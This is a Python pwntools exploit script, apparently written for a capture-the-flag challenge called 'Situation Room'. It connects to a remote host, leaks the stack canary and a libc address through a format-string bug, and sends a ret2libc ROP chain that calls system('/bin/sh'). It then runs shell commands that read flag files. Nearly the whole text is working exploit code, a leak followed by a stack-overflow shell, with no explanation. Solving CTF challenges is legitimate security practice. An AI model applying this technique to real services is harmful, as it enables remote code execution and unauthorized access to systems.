#!/usr/bin/env python3
"""Situation Room: ret2libc. The remote uses a canonical-mode pty, so the payload
must be flushed with a newline BEFORE any shell commands are sent."""
import re
import time

from pwn import context, ELF, ROP, remote, p64

context.log_level = "error"
context.arch = "amd64"
HOST, PORT = "bore.pub", 40021
l = ELF("/tmp/libc.so.6", checksec=False)
SYSTEM = l.symbols["system"]
BINSH = next(l.search(b"/bin/sh\x00"))
POPRDI = ROP(l).find_gadget(["pop rdi", "ret"]).address
RET = ROP(l).find_gadget(["ret"]).address
SCM = 0x2a1ca

p = remote(HOST, PORT)
p.recvuntil(b"Officer ID: ")
p.send(b"|%23$p|%24$p|%25$p|" + b"\x00\n")
p.recvuntil(b"Access log entry for: ")
line = p.recvuntil(b"Authority:")
parts = line.split(b"|")
canary, savedrbp, retaddr = [int(x, 16) for x in parts[1:4]]
libc = retaddr - SCM
print(f"canary={canary:#x} libc={libc:#x}")

p.recvuntil(b"Transmit orders: ")
payload = b"A" * 0x48 + p64(canary) + p64(0)
payload += p64(libc + RET) + p64(libc + POPRDI) + p64(libc + BINSH) + p64(libc + SYSTEM)
p.send(payload)
time.sleep(0.2)
p.send(b"\n")            # flush the pty line so read() returns
time.sleep(0.8)

p.sendline(b"echo MARK_START; id; cat /flag* flag* /home/*/flag* /app/flag* 2>/dev/null; echo MARK_END")
time.sleep(1.5)
try:
    out = p.recvall(timeout=6)
except Exception as e:
    out = b""
    print("recv err", e)
print("=== RAW ===")
print(out.decode("utf-8", "replace"))
m = re.search(rb"zensectf\{[^}]*\}", out)
print("FLAG:", m.group(0).decode() if m else "none")
